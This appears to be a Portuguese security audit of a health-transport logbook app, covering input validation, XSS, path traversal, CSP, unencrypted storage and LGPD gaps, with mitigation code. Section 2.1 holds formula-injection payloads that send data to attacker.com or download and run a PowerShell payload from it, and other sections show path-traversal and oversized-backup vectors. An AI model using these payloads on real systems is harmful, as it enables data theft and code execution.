# AUDITORIA DE SEGURANÇA — Diário de Bordo Saúde Barra Velha v6
**Versão auditada:** 1.15.9 (2026-03-31)  
**Data da auditoria:** 2026-12-02  
**Auditor:** Especialista em Segurança — Equipe Vox Dutra  
**Classificação:** CONFIDENCIAL — Uso interno da equipe

---

## SUMÁRIO EXECUTIVO

| Métrica | Valor |
|---------|-------|
| **Total de vulnerabilidades** | 18 |
| **CRÍTICO** | 3 |
| **ALTO** | 5 |
| **MÉDIO** | 7 |
| **BAIXO** | 3 |
| **LGPD Compliance** | PARCIAL (GAPs em criptografia, retenção, consentimento) |

> **Conclusão geral:** O app possui superfície de ataque **moderada-alta** para um aplicativo que manipula dados sensíveis de saúde (LGPD Art. 5º, 11, 12). Falhas críticas em **CSP ausente**, **validação de MIME type no Web Share**, **armazenamento sem criptografia** e **FileProvider excessivamente permissivo** exigem mitigação **antes de release em produção**.

---

## 1. VALIDAÇÃO DE ENTRADA — ZOD SCHEMAS (`src/services/db.ts`)

### 1.1 BackupDataSchema — Validação de Importação de Backup
**Arquivo:** `src/services/db.ts:375-466`  
**Severidade:** **MÉDIO**  
**CWE:** [CWE-20: Improper Input Validation](https://cwe.mitre.org/data/definitions/20.html)

**Análise:**
- Schema Zod valida estrutura e tipos básicos (strings, numbers, booleans, arrays)
- **FALHA:** Não valida **tamanho máximo** de strings (ex: `description`, `notes`, `patient`, `purpose` — podem ter MBs de dados)
- **FALHA:** Não valida **formato de data** (`departureDate`, `date`) — aceita qualquer string
- **FALHA:** `photos` (base64) — valida apenas que é array de strings, **não valida se é base64 válido, tamanho máximo, ou MIME type**
- **FALHA:** `googleDriveFolderUrl`, `whatsappNumber`, `destinationEmail` — validados apenas como string, **sem validação de formato/URL/email**

**Vetor de ataque:**
```json
{
  "trips": [{
    "id": "trip_1",
    "departureDate": "9999-99-99",
    "damageCheck": {
      "hasDamage": true,
      "description": "A".repeat(10000000),
      "photos": ["data:image/jpeg;base64," + "A".repeat(50000000)]
    },
    "patientAttendance": {
      "attended": false,
      "description": "X".repeat(10000000),
      "photos": ["data:image/jpeg;base64," + "A".repeat(50000000)]
    }
  }]
}
```

**Impacto:** DoS via estouro de memória IndexedDB, corrupção de backup, XSS persistente se dados renderizados sem escape.

**Mitigação recomendada:**
```typescript
// Adicionar ao schema
photos: z.array(z.string().refine(val => {
  // Validar base64 + tamanho máximo 2MB + MIME permitido
  const match = val.match(/^data:(image\/(jpeg|png|webp));base64,(.+)$/);
  if (!match) return false;
  const sizeBytes = Math.round((match[3].length * 3) / 4);
  return sizeBytes <= 2 * 1024 * 1024;
}, "Foto inválida ou >2MB")),

description: z.string().max(5000),
notes: z.string().max(10000),
patient: z.string().max(200),
purpose: z.string().max(500),

googleDriveFolderUrl: z.string().url().optional().or(z.literal('')),
whatsappNumber: z.string().regex(/^\d{10,13}$/).optional().or(z.literal('')),
destinationEmail: z.string().email().optional().or(z.literal('')),

departureDate: z.string().regex(/^\d{2}\/\d{2}\/\d{4}$|^\d{4}-\d{2}-\d{2}$/),
```

---

### 1.2 Validação de Formulário TripForm (`src/components/TripForm.tsx`)
**Severidade:** **BAIXO**  
**CWE:** [CWE-20](https://cwe.mitre.org/data/definitions/20.html)

**Análise:**
- Validações client-side presentes (campos obrigatórios, descrições quando flags ativas)
- **FALHA:** `originCity` (linha 579-583) — input text livre, **sem sanitização**, usado em relatórios
- **FALHA:** `damageDescription`, `patientAbsenceReason`, `extraServiceDescription`, `notes` — textareas **sem limite de caracteres** e **sem sanitização HTML**
- **FALHA:** `patient`, `purpose` (LGPD) — inputs livres, **sem validação de PII excessivo**

**Mitigação:** Adicionar `maxLength`, sanitização com `DOMPurify` antes de salvar no IndexedDB, validação de PII (CPF, nome completo, etc.) se LGPD ativado.

---

## 2. XSS / INJEÇÃO — RENDERIZAÇÃO DE DADOS

### 2.1 exportService.ts — Geração de HTML/PDF/Excel/Text com Dados Não Sanitizados
**Arquivo:** `src/services/exportService.ts`  
**Severidade:** **ALTO**  
**CWE:** [CWE-79: Cross-site Scripting](https://cwe.mitre.org/data/definitions/79.html) | [CWE-943: Improper Neutralization of Special Elements in Data](https://cwe.mitre.org/data/definitions/943.html)

**Análise:**
- `generateTextBlob` (linha 143-236): Concatena strings **diretamente** sem escape — dados de `trip.notes`, `trip.patient`, `trip.purpose`, `damageCheck.description`, `patientAttendance.description`, `extraServices.description` vão para o blob
- `generatePdfBlob` (linha 238-247): **Wrapper que apenas muda MIME type** para `application/pdf` — **conteúdo continua sendo texto plano**, não PDF real
- `generateExcelBlob` (linha 33-141): Usa `XLSX.utils.aoa_to_sheet` — **XLSX sanitiza células automaticamente**, mas fórmulas maliciosas (`=CMD|'/C calc'!A0`) podem ser injetadas via `notes`, `description` etc.
- `generateOvertimePdfBlob` (linha 249-283): Mesmo problema do text blob

**Vetor de ataque (XLSX Formula Injection):**
```typescript
// Usuário insere em "Observações" ou "Descrição da avaria":
"=HYPERLINK(\"http://attacker.com/steal?data=\"&A1:A100)"

// Ou fórmula de execução (CSV injection):
"=cmd|'/C powershell -c iex(iwr attacker.com/payload)'!A0"
```

**Vetor de ataque (XSS no visualizador de texto/PDF):**
Se o blob for aberto em navegador via `blob:` URL e renderizado como HTML (ex: visualizador PDF.js carrega como texto), scripts em `notes` executam.

**Mitigação recomendada:**
```typescript
// Sanitizar TODOS os campos de texto antes de colocar no relatório
import { sanitize } from 'dompurify';

function escapeForText(value: string): string {
  return sanitize(value, { ALLOWED_TAGS: [], ALLOWED_ATTR: [] });
}

function escapeForExcel(value: string): string {
  // Prevenir formula injection: prefixar com ' se começa com =, +, -, @
  const clean = sanitize(value, { ALLOWED_TAGS: [], ALLOWED_ATTR: [] });
  return /^[=+\-@]/.test(clean) ? "'" + clean : clean;
}

// Aplicar em generateExcelBlob, generateTextBlob, generateOvertimePdfBlob
```

---

### 2.2 MonthlyReport.tsx — Renderização de Dados na UI (React JSX)
**Arquivo:** `src/components/MonthlyReport.tsx:506-632`  
**Severidade:** **MÉDIO**  
**CWE:** [CWE-79](https://cwe.mitre.org/data/definitions/79.html)

**Análise:**
- React **escapa automaticamente** strings em JSX (`{trip.notes}`, `{trip.driverName}`, etc.) — **proteção nativa contra XSS**
- **EXCEÇÃO:** `PhotoGalleryWithViewer` recebe `photos` (base64 data URLs) — **renderiza `<img src={base64}>`** — **seguro se base64 validado na origem**
- **RISCO:** Se `PhotoGalleryWithViewer` usar `dangerouslySetInnerHTML` ou `srcdoc` — **verificar implementação**

**Verificação necessária:** Confirmar que `PhotoGalleryWithViewer` usa apenas `<img src={photo} />` e não `dangerouslySetInnerHTML`.

---

### 2.3 TripForm.tsx — Foto Base64 em Input/Preview
**Arquivo:** `src/components/TripForm.tsx:298-405, 833-884, 1115-1171`  
**Severidade:** **BAIXO**  
**CWE:** [CWE-79](https://cwe.mitre.org/data/definitions/79.html)

**Análise:**
- Fotos comprimidas via `compressImageFile` → `canvas.toDataURL('image/jpeg', quality)` — **gera data URL válido**
- Exibidas via `<img src={dataUrl} />` em `PhotoGalleryWithViewer` — **seguro**
- **RISCO residual:** Se atacante conseguir injetar base64 malicioso via backup import (ver 1.1), preview renderiza — mitigado se validação de backup adicionada

---

## 3. PATH TRAVERSAL — MANIPULAÇÃO DE ARQUIVOS

### 3.1 fileHandler.ts — Web Share API & Download
**Arquivo:** `src/utils/fileHandler.ts`  
**Severidade:** **ALTO**  
**CWE:** [CWE-22: Path Traversal](https://cwe.mitre.org/data/definitions/22.html) | [CWE-436: Interpretation Conflict](https://cwe.mitre.org/data/definitions/436.html)

**Análise:**
- `downloadBlob` (linha 6-22): Usa `filename` **diretamente** em `a.download` — **sem sanitização de path traversal** (`../../../etc/passwd`)
- `shareFileOnly` (linha 74-141): Cria `File([blob], filename, { type: mimeType })` — **filename passado para Web Share API**
- `openPdfBlobInNewTabOrApp` (linha 28-50): Mesmo padrão
- **FALHA CRÍTICA:** `mimeType = blob.type || 'application/pdf'` (linha 80, 148) — **confia no `blob.type` fornecido pelo caller** — pode ser spoofado

**Vetor de ataque:**
```typescript
// Caller malicioso (ou backup corrompido) passa:
const maliciousBlob = new Blob(['<script>steal()</script>'], { 
  type: 'text/html' // Spoofed MIME
});
await shareFileOnly(maliciousBlob, '../../../malicious.html');
// Ou:
downloadBlob(maliciousBlob, '../../evil.exe');
```

**Impacto:**
- **Desktop:** Download de arquivo com nome/path controlado pelo atacante
- **Android Web Share:** Se MIME type spoofado, app destinatário pode interpretar errado (ex: `application/x-sh` → execução)
- **FileProvider:** `file_paths.xml` expõe `/` (root do external storage) — **path traversal possível se FileProvider usado para compartilhar arquivos locais**

**Mitigação recomendada:**
```typescript
// Sanitizar filename
function sanitizeFilename(name: string): string {
  return name
    .replace(/[\\/:*?"<>|]/g, '_')  // Remover chars perigosos
    .replace(/\.\.+/g, '_')          // Prevenir path traversal
    .substring(0, 255);              // Limite tamanho
}

// Validar MIME type contra whitelist
const ALLOWED_MIME_TYPES = [
  'application/pdf',
  'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet',
  'text/plain',
  'image/jpeg',
  'image/png',
];

function validateMimeType(type: string): string {
  return ALLOWED_MIME_TYPES.includes(type) ? type : 'application/pdf';
}

// Aplicar em downloadBlob, shareFileOnly, openPdfBlobInNewTabOrApp
```

---

### 3.2 FileProvider Configuration (`android/app/src/main/res/xml/file_paths.xml`)
**Severidade:** **CRÍTICO**  
**CWE:** [CWE-552: Files or Directories Accessible to External Parties](https://cwe.mitre.org/data/definitions/552.html)

**Arquivo:**
```xml
<paths>
    <external-path name="my_images" path="." />
    <cache-path name="my_cache_images" path="." />
</paths>
```

**Análise:**
- `path="."` expõe **todo o armazenamento externo** (`/storage/emulated/0/`) e **todo o cache** do app
- Qualquer app com permissão `android.permission.READ_EXTERNAL_STORAGE` pode acessar **arquivos privados do app** via `content://com.barrassaude.diario.fileprovider/...`
- **Viola princípio de menor privilégio** — deveria expor apenas diretório específico (`files/`, `cache/`, ou subdiretório dedicado)

**Mitigação:**
```xml
<!-- Apenas diretório dedicado para compartilhamento -->
<files-path name="shared_files" path="shared/" />
<cache-path name="shared_cache" path="shared/" />
```

---

### 3.3 Backup Import/Export — JSON Arbitrário
**Arquivo:** `src/services/db.ts:471-674`  
**Severidade:** **MÉDIO**  
**CWE:** [CWE-20](https://cwe.mitre.org/data/definitions/20.html) | [CWE-502: Deserialization of Untrusted Data](https://cwe.mitre.org/data/definitions/502.html)

**Análise:**
- `importDatabaseFromJSON` parseia JSON **não confiável** (arquivo do usuário)
- Zod valida estrutura mas **não valida conteúdo semântico** (ver 1.1)
- **RISCO:** Backup malicioso pode injetar dados que causam DoS (strings gigantes, arrays massivos), XSS persistente (ver 2.1), ou corrupção de estado

**Mitigação:** Ver 1.1 + limitar tamanho do arquivo de backup (ex: 10MB), validar contagem de registros (ex: máx 10000 viagens).

---

## 4. CSP / HEADERS — POLÍTICA DE SEGURANÇA DE CONTEÚDO

### 4.1 Ausência Total de CSP
**Arquivos:** `index.html`, `vite.config.ts`, `capacitor.config.ts`  
**Severidade:** **CRÍTICO**  
**CWE:** [CWE-693: Protection Mechanism Failure](https://cwe.mitre.org/data/definitions/693.html) | [CWE-1021: Improper Restriction of Rendered UI Layers](https://cwe.mitre.org/data/definitions/1021.html)

**Evidência:**
- `index.html`: **NENHUM** `<meta http-equiv="Content-Security-Policy">`
- `vite.config.ts`: **NENHUM** plugin CSP, **NENHUM** header configurado
- `capacitor.config.ts`: Configuração mínima, sem `server.headers` ou CSP

**Impacto:**
- **XSS não mitigado** — se qualquer vetor de injeção existir (backup, input, shared file), script executa com privilégios totais
- **Mixed content** — não bloqueado
- **Inline scripts/styles** — permitidos (necessário para React dev, mas perigoso em prod)
- **Data URLs** — permitidos (necessário para fotos base64, mas vetor de XSS)
- **PWA/Service Worker** — sem `script-src` restrito, SW pode ser injetado

**Mitigação recomendada — CSP para Capacitor/React:**
```html
<!-- index.html — adicionar no <head> -->
<meta http-equiv="Content-Security-Policy"
  content="
    default-src 'self' data: blob: filesystem:;
    script-src 'self' 'wasm-unsafe-eval';
    style-src 'self' 'unsafe-inline';
    img-src 'self' data: blob: filesystem: https:;
    font-src 'self' data:;
    connect-src 'self' https://wa.me https://drive.google.com https://mail.google.com;
    frame-src 'self';
    worker-src 'self' blob:;
    manifest-src 'self';
    form-action 'self';
    base-uri 'self';
    object-src 'none';
    frame-ancestors 'none';
  ">
```

**Notas para Capacitor Android:**
- `'wasm-unsafe-eval'` necessário para pdfjs-dist/wasm
- `data:` e `blob:` necessários para fotos base64 e PDF blob
- `filesystem:` necessário para Capacitor file access
- `connect-src` para WhatsApp/Drive/Email links

**Vite config (para dev + build):**
```typescript
// vite.config.ts — adicionar plugin
import { defineConfig } from 'vite';

export default defineConfig({
  // ...existing config
  server: {
    headers: {
      'Content-Security-Policy': "default-src 'self' data: blob: filesystem:; script-src 'self' 'wasm-unsafe-eval'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob: filesystem: https:; connect-src 'self' https://wa.me https://drive.google.com https://mail.google.com;",
    },
  },
});
```

---

### 4.2 Security Headers Adicionais Ausentes
**Severidade:** **MÉDIO**

| Header | Status | Recomendação |
|--------|--------|--------------|
| `X-Content-Type-Options: nosniff` | ❌ Ausente | Adicionar via meta tag ou server header |
| `X-Frame-Options: DENY` | ❌ Ausente | Adicionar (prevenir clickjacking) |
| `Referrer-Policy: strict-origin-when-cross-origin` | ❌ Ausente | Adicionar |
| `Permissions-Policy` | ❌ Ausente | Restringir `camera`, `microphone`, `geolocation` se não usados |

---

## 5. ARMAZENAMENTO SEGURO — INDEXEDDB & DADOS SENSÍVEIS

### 5.1 Dados Sensíveis em Cleartext no IndexedDB
**Arquivo:** `src/services/db.ts`, `src/types/index.ts`  
**Severidade:** **CRÍTICO**  
**CWE:** [CWE-312: Cleartext Storage of Sensitive Information](https://cwe.mitre.org/data/definitions/312.html)  
**LGPD:** Art. 6º (segurança), Art. 46 (medidas técnicas), Art. 11 (dados sensíveis)

**Dados armazenados sem criptografia:**
| Store | Campos Sensíveis (LGPD Art. 5º II, 11) |
|-------|----------------------------------------|
| `trips` | `patient` (nome), `purpose` (condição de saúde), `patientAttendance.description` (justificativa médica), `patientAttendance.photos` (fotos de paciente), `damageCheck.photos`, `notes` |
| `drivers` | `name` (PII) |
| `vehicles` | `plate` (identificador) |
| `settings` | `whatsappNumber`, `destinationEmail`, `googleDriveFolderUrl` |
| `overtime` | `destination`, `notes`, `vehiclePlate` |

**Riscos:**
- **Acesso físico ao dispositivo** → IndexedDB legível via DevTools / `adb backup` / forensic tools
- **Backup exportado** → JSON em cleartext (ver 3.3)
- **Malware/outro app** (se rooted) → acesso direto ao sandbox
- **LGPD violação:** Dados de saúde (Art. 11) sem criptografia = **não conformidade**

**Mitigação recomendada — Criptografia no Nível de Aplicação:**
```typescript
// Novo módulo: src/services/encryption.ts
import { subtle, getRandomValues } from 'crypto';

const KEY_NAME = 'diario_bordo_master_key';
const ALGORITHM = { name: 'AES-GCM', length: 256 };
const IV_LENGTH = 12;
const SALT_LENGTH = 16;
const ITERATIONS = 100000;

async function deriveKey(password: string, salt: Uint8Array): Promise<CryptoKey> {
  const encoder = new TextEncoder();
  const keyMaterial = await subtle.importKey(
    'raw', encoder.encode(password), 'PBKDF2', false, ['deriveKey']
  );
  return subtle.deriveKey(
    { name: 'PBKDF2', salt, iterations: ITERATIONS, hash: 'SHA-256' },
    keyMaterial,
    ALGORITHM,
    false,
    ['encrypt', 'decrypt']
  );
}

export async function encryptData(data: string, password: string): Promise<string> {
  const salt = getRandomValues(new Uint8Array(SALT_LENGTH));
  const iv = getRandomValues(new Uint8Array(IV_LENGTH));
  const key = await deriveKey(password, salt);
  const encoded = new TextEncoder().encode(data);
  const ciphertext = await subtle.encrypt({ name: 'AES-GCM', iv }, key, encoded);
  const result = new Uint8Array(salt.length + iv.length + ciphertext.byteLength);
  result.set(salt, 0);
  result.set(iv, salt.length);
  result.set(new Uint8Array(ciphertext), salt.length + iv.length);
  return btoa(String.fromCharCode(...result));
}

export async function decryptData(encryptedB64: string, password: string): Promise<string> {
  const data = Uint8Array.from(atob(encryptedB64), c => c.charCodeAt(0));
  const salt = data.slice(0, SALT_LENGTH);
  const iv = data.slice(SALT_LENGTH, SALT_LENGTH + IV_LENGTH);
  const ciphertext = data.slice(SALT_LENGTH + IV_LENGTH);
  const key = await deriveKey(password, salt);
  const decrypted = await subtle.decrypt({ name: 'AES-GCM', iv }, key, ciphertext);
  return new TextDecoder().decode(decrypted);
}
```

**Integração no db.ts:**
```typescript
// Criptografar ANTES de salvar campos sensíveis
const SENSITIVE_FIELDS = ['patient', 'purpose', 'notes', 'description', 'patientAbsenceReason'];

async function encryptTrip(trip: Trip, password: string): Promise<Trip> {
  const encrypted = { ...trip };
  for (const field of SENSITIVE_FIELDS) {
    if (encrypted[field]) {
      encrypted[field] = await encryptData(encrypted[field], password);
    }
  }
  // Fotos base64 já são "dados" — criptografar array inteiro
  if (encrypted.damageCheck?.photos?.length) {
    encrypted.damageCheck.photos = await Promise.all(
      encrypted.damageCheck.photos.map(p => encryptData(p, password))
    );
  }
  if (encrypted.patientAttendance?.photos?.length) {
    encrypted.patientAttendance.photos = await Promise.all(
      encrypted.patientAttendance.photos.map(p => encryptData(p, password))
    );
  }
  return encrypted;
}
```

**Gestão de chave:** Derivar de PIN/biometria do usuário (WebAuthn / Credential Management API) — **não hardcoded**.

---

### 5.2 Backup Export Inclui Dados Sensíveis em Cleartext
**Arquivo:** `src/services/db.ts:471-498`  
**Severidade:** **ALTO**  
**LGPD:** Art. 46, 48 (vazamento de dados sensíveis em backup)

**Análise:** `exportDatabaseToJSON` serializa **tudo** — incluindo `patient`, `purpose`, `photos` (base64 de pacientes), `whatsappNumber`, `email`.

**Mitigação:**
- Opção "Exportar sem dados de pacientes" (já existe `includePatientInReport` para relatórios, aplicar no backup)
- Criptografar backup com senha do usuário (AES-GCM)
- Avisar explicitamente: "Este backup contém dados sensíveis de saúde (LGPD Art. 11)"

---

## 6. WEB SHARE API — VALIDAÇÃO DE ARQUIVOS COMPARTILHADOS

### 6.1 shareFileOnly — MIME Type Spoofing & File Validation
**Arquivo:** `src/utils/fileHandler.ts:74-141`  
**Severidade:** **ALTO**  
**CWE:** [CWE-436](https://cwe.mitre.org/data/definitions/436.html) | [CWE-20](https://cwe.mitre.org/data/definitions/20.html)

**Análise detalhada:**
```typescript
// Linha 80: CONFIA no blob.type vindo do caller
const mimeType = blob.type || 'application/pdf';
const file = new File([blob], filename, { type: mimeType });

// Linha 95-98: Passa direto para navigator.share
await navigator.share({ files: [file], title: filename });
```

**Problemas:**
1. **MIME type não validado** — attacker pode passar `application/x-executable`, `text/html`, `application/pdf` com conteúdo malicioso
2. **Filename não sanitizado** — path traversal (ver 3.1)
3. **Tamanho do arquivo não limitado** — DoS via arquivo gigante
4. **Sem validação de conteúdo** — blob pode ser qualquer coisa

**Cenário de ataque real:**
1. Usuário importa backup malicioso com `trip.notes` contendo payload XSS
2. Usuário gera relatório → `generateTextBlob` inclui payload
3. Usuário compartilha via WhatsApp → `shareFileOnly` envia `text/plain` com XSS
4. Se destinatário abre em navegador vulnerável → execução

**Mitigação:** Ver 3.1 + adicionar:
```typescript
// Validar tamanho máximo
const MAX_SHARE_SIZE = 50 * 1024 * 1024; // 50MB
if (blob.size > MAX_SHARE_SIZE) {
  throw new Error('Arquivo muito grande para compartilhar (máx 50MB)');
}

// Validar se conteúdo corresponde ao MIME declarado (heurística)
async function validateBlobContent(blob: Blob, declaredType: string): Promise<boolean> {
  if (declaredType === 'application/pdf') {
    const buf = await blob.slice(0, 5).arrayBuffer();
    return new Uint8Array(buf)[0] === 0x25 && new Uint8Array(buf)[1] === 0x50; // %P
  }
  if (declaredType.startsWith('image/')) {
    const buf = await blob.slice(0, 12).arrayBuffer();
    const u8 = new Uint8Array(buf);
    // JPEG: FF D8 FF, PNG: 89 50 4E 47, WebP: 52 49 46 46
    return (u8[0]===0xFF&&u8[1]===0xD8) || 
           (u8[0]===0x89&&u8[1]===0x50&&u8[2]===0x4E&&u8[3]===0x47) ||
           (u8[0]===0x52&&u8[1]===0x49&&u8[2]===0x46&&u8[3]===0x46);
  }
  return true; // text/* etc - não validar
}
```

---

### 6.2 Intenções de Compartilhamento — WhatsApp, Email, Drive
**Arquivo:** `src/utils/fileHandler.ts:180-263`  
**Severidade:** **MÉDIO**

**Análise:**
- `openWhatsAppChatDirect`: Usa `wa.me` URL com `text` parameter — **URL encoding feito**, seguro
- `openEmailClient`: `mailto:` com `encodeURIComponent` — **seguro**
- `openGoogleDriveDirect`: Abre URL configurada — **confia em `settings.googleDriveFolderUrl`** (user-controlled)

**Risco:** `googleDriveFolderUrl` salvo nas settings sem validação de URL — **open redirect / SSRF** se usado em contexto perigoso (não é o caso aqui, apenas `window.open`).

**Mitigação:** Validar URL no `saveSettings` (Zod schema com `.url()`).

---

## 7. PERMISSÕES ANDROID — MANIFEST & CAPACITOR

### 7.1 AndroidManifest.xml — Permissões Declaradas
**Arquivo:** `android/app/src/main/AndroidManifest.xml`  
**Severidade:** **BAIXO** (configuração atual OK, mas incompleta)

**Análise:**
```xml
<uses-permission android:name="android.permission.INTERNET" />
```
- **Apenas INTERNET declarada** — correto para app offline-first
- **NÃO declaradas (e não necessárias):** `CAMERA`, `READ_EXTERNAL_STORAGE`, `WRITE_EXTERNAL_STORAGE`, `ACCESS_FINE_LOCATION`, `RECORD_AUDIO`
- **Câmera:** Usada via `<input type="file" capture="environment">` — **não precisa permissão nativa** (WebView handles)
- **Armazenamento:** Usa FileProvider + Web Share — **não precisa permissões de storage** (Android 10+ scoped storage)

**Gap:** `android:allowBackup="true"` (linha 5) — **permite backup ADB do sandbox** → dados sensíveis extraíveis via `adb backup` mesmo sem root.

**Mitigação:**
```xml
<application
    android:allowBackup="false"
    android:fullBackupContent="@xml/backup_rules"
    ...>
```

Criar `res/xml/backup_rules.xml`:
```xml
<full-backup-content>
    <exclude domain="database" path="." />
    <exclude domain="sharedpref" path="." />
    <exclude domain="file" path="." />
</full-backup-content>
```

---

### 7.2 Network Security Config — Ausente
**Severidade:** **MÉDIO**  
**CWE:** [CWE-319: Cleartext Transmission of Sensitive Information](https://cwe.mitre.org/data/definitions/319.html)

**Análise:** Não existe `res/xml/network_security_config.xml` — **tráfego cleartext permitido** (HTTP).
- App é **offline-first** — não faz requisições de rede próprias
- **EXCEÇÃO:** `openWhatsAppChatDirect` → `https://wa.me/`, `openGoogleDriveDirect` → `https://drive.google.com`, `mailto:` — **todas HTTPS, seguro**
- **Risco residual:** Se futuro update adicionar API/backend, tráfego HTTP seria permitido

**Mitigação:** Adicionar `network_security_config.xml` bloqueando cleartext:
```xml
<?xml version="1.0" encoding="utf-8"?>
<network-security-config>
    <base-config cleartextTrafficPermitted="false">
        <trust-anchors>
            <certificates src="system" />
        </trust-anchors>
    </base-config>
    <domain-config cleartextTrafficPermitted="false">
        <domain includeSubdomains="true">wa.me</domain>
        <domain includeSubdomains="true">drive.google.com</domain>
        <domain includeSubdomains="true">mail.google.com</domain>
    </domain-config>
</network-security-config>
```

Referenciar no Manifest:
```xml
<application
    android:networkSecurityConfig="@xml/network_security_config"
    ...>
```

---

### 7.3 Capacitor Plugins — Permissões Implícitas
**Arquivo:** `capacitor.config.ts`, `package.json`  
**Severidade:** **BAIXO**

**Plugins instalados:** `@capacitor/android`, `@capacitor/core`, `@capacitor/cli` — **core apenas**
- **NENHUM** plugin de câmera, filesystem, geolocation, share, haptics, etc. instalado
- App usa **APIs Web nativas** (`navigator.share`, `<input capture>`, `navigator.storage`) — **sem plugins nativos**, superfície de ataque reduzida

**Verificação:** `package.json` confirma — apenas core Capacitor.

---

## 8. LGPD / DADOS SENSÍVEIS — COMPLIANCE CHECKLIST

| Requisito LGPD | Status | Evidência / Gap |
|----------------|--------|-----------------|
| **Art. 5º I - Finalidade** | ✅ | App tem finalidade específica (diário de bordo transporte sanitário) |
| **Art. 5º II - Adequação** | ⚠️ PARCIAL | Dados de saúde coletados, mas **sem criptografia** (Art. 46) |
| **Art. 5º III - Necessidade** | ✅ | Coleta mínima: nome paciente, finalidade, fotos comprovante |
| **Art. 5º IV - Livre acesso** | ❌ FALHA | Usuário **não pode visualizar/editar/apagar** seus dados de paciente facilmente (apenas via formulário de viagem) |
| **Art. 5º V - Qualidade** | ⚠️ PARCIAL | Validação básica, mas **sem verificação de exatidão** |
| **Art. 5º VI - Transparência** | ❌ FALHA | **Sem política de privacidade**, sem termo de consentimento claro no app |
| **Art. 5º VII - Segurança** | ❌ FALHA CRÍTICA | **Sem criptografia**, sem CSP, backup cleartext, FileProvider aberto |
| **Art. 5º VIII - Prevenção** | ❌ FALHA | **Sem logs de acesso**, sem detecção de vazamento |
| **Art. 5º IX - Não discriminação** | ✅ | Não aplicável |
| **Art. 6º - Bases legais** | ⚠️ PARCIAL | **Consentimento implícito** (checkbox LGPD desligado por padrão), mas **sem registro de consentimento** (timestamp, versão, IP) |
| **Art. 7º - Consentimento** | ❌ FALHA | Checkbox `enablePatientAndPurpose` **não é consentimento válido** (não informa finalidade, não permite revogação granular) |
| **Art. 11 - Dados sensíveis** | ❌ FALHA CRÍTICA | Dados de saúde (paciente, finalidade, fotos) **armazenados em cleartext**, **sem criptografia**, **sem controle de acesso** |
| **Art. 12 - Dados de crianças/adolescentes** | N/A | Não coleta intencionalmente |
| **Art. 16 - Direitos do titular** | ❌ FALHA | **Sem portal do titular** — não há como exercer acesso, retificação, eliminação, portabilidade, oposição |
| **Art. 18 - Retificação** | ⚠️ PARCIAL | Pode editar viagem, mas **não há trilha de auditoria** |
| **Art. 19 - Eliminação** | ⚠️ PARCIAL | Pode deletar viagem, mas **backup pode conter dados antigos** |
| **Art. 20 - Portabilidade** | ❌ FALHA | Backup JSON **não estruturado para portabilidade** (formato proprietário) |
| **Art. 46 - Medidas técnicas** | ❌ FALHA CRÍTICA | **Sem criptografia**, **sem pseudonimização**, **sem logs**, **sem CSP** |
| **Art. 48 - Comunicação de incidente** | ❌ FALHA | **Sem plano de resposta a incidentes**, sem canal de notificação à ANPD |

**Score LGPD: ~35% (NÃO CONFORME)**

---

## 9. RESUMO DE VULNERABILIDADES POR SEVERIDADE

### CRÍTICO (3)
| ID | Título | Arquivo | CWE | Ação Imediata |
|----|--------|---------|-----|---------------|
| SEC-001 | Ausência total de CSP | `index.html`, `vite.config.ts` | CWE-693 | Implementar CSP estrito antes de release |
| SEC-002 | Dados sensíveis de saúde em cleartext no IndexedDB | `db.ts`, `types/index.ts` | CWE-312 | Criptografia AES-GCM no nível de aplicação |
| SEC-003 | FileProvider expõe todo armazenamento externo | `android/app/src/main/res/xml/file_paths.xml` | CWE-552 | Restringir a `files-path name="shared" path="shared/"` |

### ALTO (5)
| ID | Título | Arquivo | CWE | Ação |
|----|--------|---------|-----|------|
| SEC-004 | XSS/Formula Injection em relatórios (Excel/Text/PDF) | `exportService.ts` | CWE-79, CWE-943 | Sanitizar com DOMPurify + escape fórmulas Excel |
| SEC-005 | MIME type spoofing no Web Share API | `fileHandler.ts:74-141` | CWE-436 | Validar MIME contra whitelist + validar conteúdo |
| SEC-006 | Path traversal em filename (download/share) | `fileHandler.ts:6-22, 74-141` | CWE-22 | Sanitizar filename (remover `../`, chars perigosos) |
| SEC-007 | Backup export inclui dados sensíveis cleartext | `db.ts:471-498` | CWE-312, LGPD Art.11 | Criptografar backup + opção excluir dados paciente |
| SEC-008 | `android:allowBackup="true"` permite extração via ADB | `AndroidManifest.xml:5` | CWE-552 | `allowBackup="false"` + backup_rules.xml |

### MÉDIO (7)
| ID | Título | Arquivo | CWE | Ação |
|----|--------|---------|-----|------|
| SEC-009 | Zod schema não valida tamanhos, formatos, base64 | `db.ts:375-466` | CWE-20 | Adicionar `.max()`, `.regex()`, `.refine()` para fotos |
| SEC-010 | Headers de segurança ausentes (X-Frame-Options, etc.) | `index.html`, `vite.config.ts` | CWE-693 | Adicionar meta tags + server headers |
| SEC-011 | Network Security Config ausente | `android/` | CWE-319 | Criar `network_security_config.xml` com cleartext=false |
| SEC-012 | Validação de URL `googleDriveFolderUrl` ausente | `db.ts:385`, `fileHandler.ts:236-245` | CWE-20 | Adicionar `.url()` no Zod schema |
| SEC-013 | Inputs livres sem sanitização (originCity, descriptions) | `TripForm.tsx` | CWE-20, CWE-79 | Adicionar `maxLength` + DOMPurify no save |
| SEC-014 | Consentimento LGPD inválido (checkbox não informado) | `TripForm.tsx:1382-1411`, `types/index.ts:105` | LGPD Art.7 | Implementar consentimento granular com registro |
| SEC-015 | Sem direitos do titular (acesso, retificação, eliminação) | App-wide | LGPD Art.16-20 | Criar tela "Meus Dados" / portal do titular |

### BAIXO (3)
| ID | Título | Arquivo | CWE | Ação |
|----|--------|---------|-----|------|
| SEC-016 | `PhotoGalleryWithViewer` — verificar `dangerouslySetInnerHTML` | `components/PhotoViewerModal.tsx` | CWE-79 | Code review confirmar uso seguro de `<img>` |
| SEC-017 | Permissões Android desnecessárias não declaradas (OK) | `AndroidManifest.xml` | - | Manter mínimo (apenas INTERNET) |
| SEC-018 | Capacitor plugins mínimos (OK) | `package.json` | - | Manter — não adicionar plugins desnecessários |

---

## 10. PLANO DE MITIGAÇÃO PRIORIZADO

### FASE 1 — BLOQUEADORES DE RELEASE (CRÍTICO/ALTO) — **ANTES DE PRODUÇÃO**
| Prioridade | Task | Esforço | Responsável |
|------------|------|---------|-------------|
| P0 | Implementar CSP completo | 4h | Security + Frontend |
| P0 | Criptografar campos sensíveis no IndexedDB (AES-GCM) | 8h | Security + Backend |
| P0 | Corrigir FileProvider (`file_paths.xml`) | 1h | Android |
